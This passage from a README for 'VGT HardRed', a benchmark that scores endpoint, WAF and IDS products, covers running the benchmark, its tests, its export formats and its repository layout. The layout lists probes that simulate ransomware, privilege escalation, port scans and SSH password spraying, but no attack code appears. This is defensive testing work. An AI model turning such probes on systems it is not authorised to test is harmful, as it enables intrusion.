### 6.3 Configure Target VM & Run Benchmarks
1. Copy `configs/targets.example.json` to `configs/targets.json` and set your SSH key path (`ssh_key`), VM name, and contender snapshot names.
2. Execute a full multi-contender benchmark or evaluate a single contender:
```bash
# Run against all configured contenders in configs/targets.json
python -m vgt_hardred run --config configs/targets.json --results-dir results

# Run against a single contender (e.g., after updating its configuration or ruleset)
python -m vgt_hardred run --config configs/targets.json --contenders gedefense --results-dir results

# Re-compute all 4-axis scorecards, OCSF/SARIF/ATT&CK exports, CSV, and Glass 2100 HTML dashboard from saved raw runs
python -m vgt_hardred rescore --config configs/targets.json --results-dir results
```

### 6.4 Run Unit & Security Boundary Tests (`VERIFIED` on `v1.4.0`)
```bash
# Python unit & measurement tests (42 passed in 10.82s: Regime A/B/C, 403/429 isolation, OCSF/SARIF/ATT&CK, path jail)
python -m pytest -q

# Go probe unit tests (pass: hardred-netbench + hardred-probe incl. jail traversal rejection)
cd probes && go test -count=1 -v ./...
```

---

## 7. Standardized Forensic & Audit Exports

Every benchmark run writes deterministic, machine-verifiable artifacts under `results/`:
- **`results/<contender>/scorecard.json` & `meta.json`:** Complete per-case ground truth, raw telemetry alerts, TTFA timestamps, pre-kill damage counts, and performance metrics.
- **`results/<contender>/<contender>.ocsf.jsonl`:** Open Cybersecurity Schema Framework (`v1.9.0`) Detection Finding (`class_uid: 2004`) stream.
- **`results/<contender>/<contender>.sarif.json`:** OASIS SARIF `v2.1.0` report for automated security dashboards.
- **`results/<contender>/<contender>.attack_layer.json`:** MITRE ATT&CK Navigator `v4.5` layer file for visual coverage inspection.
- **`results/FINAL_BENCHMARK_REPORT.md` & `results/VGT_HardRed_Comparison.csv`:** Full multi-contender ranking tables and per-case comparison matrix.
- **`results/VGT_HardRed_Dashboard.html`:** Standalone, zero-external-dependency interactive **VGT Glass 2100 HTML5 Dashboard**.

---

## 8. Repository Structure & Licensing

```text
redhard/
├── assets/
│   └── vgtcode.png                 # Vision Gaia Technology emblem
├── configs/
│   ├── benchmark_matrix.json       # 6-domain benchmark profile definition
│   ├── targets.example.json        # Sanitized hypervisor & contender configuration template
│   └── targets.json                # Default benchmark configuration
├── probes/                         # First-party static Go probes (AGPL-3.0-only)
│   ├── cmd/hardred-probe/          # Endpoint kernel, memfd, LPE & ransomware simulator
│   ├── cmd/hardred-netbench/       # HTTP load, velocity burst, TCP portscan & SSH spray tool
│   └── internal/{jail,metrics,netbench,probe}/
├── scripts/
│   └── bootstrap_third_party.py    # Deterministic builder for Go probes & pinned OSI suites
├── tests/
│   └── test_hardred.py             # Scoring, exporter schema & fail-closed jail unit tests
├── third_party/
│   └── THIRD_PARTY_NOTICES.md      # Upstream commits, SHA-256 digests & OSI license notices
├── vgt_hardred/                    # First-party Python 3.11+ orchestrator (AGPL-3.0-only)
│   ├── adapters/                   # Pluggable contender adapters (baseline, gedefense, wazuh, crowdsec)
│   ├── runners/                    # 6 domain execution engines (waf, netids, endpoint, malware, compliance, perf)
│   ├── cli.py                      # CLI entry point (run, rescore)
│   ├── exporters.py                # OCSF 1.9.0, SARIF 2.1.0 & MITRE ATT&CK Navigator exporters
│   ├── models.py                   # Strict dataclasses for GroundTruthCase, CaseResult & Scorecards
│   ├── report_glass.py             # Markdown report, CSV & VGT Glass 2100 HTML5 dashboard generator
│   ├── scoring.py                  # 4-Axis mathematical scoring & AMTSO/WCP gate engine
│   └── vm_control.py               # Hypervisor snapshot restore & out-of-band SSH/SCP controller
├── ARCHITECTURE.md                 # Architectural & mathematical specification
├── CHANGELOG.md                    # Release history
├── LICENSE                         # GNU Affero General Public License v3.0 (AGPL-3.0-only)
├── README.md                       # Primary documentation (English)
├── README.de.md                    # German documentation (Deutsch)
├── README.ru.md                    # Russian documentation (Русский)
├── README.zh.md                    # Simplified Chinese documentation (中文)
├── SECURITY.md                     # Responsible use & vulnerability reporting policy
├── THIRD_PARTY_NOTICES.md          # Complete third-party attribution & license ledger
├── VERSION                         # Release version (1.4.0)
└── pyproject.toml                  # Python package manifest
```

### License
- **First-Party Code:** Licensed under the **GNU Affero General Public License v3.0 only (`AGPL-3.0-only`)** — see [LICENSE](LICENSE).
- **Third-Party Benchmark Suites:** Governed by their respective upstream open-source licenses (`MIT`, `Apache-2.0`, `GPL-2.0`, `GPL-3.0`) as documented in [THIRD_PARTY_NOTICES.md](THIRD_PARTY_NOTICES.md).
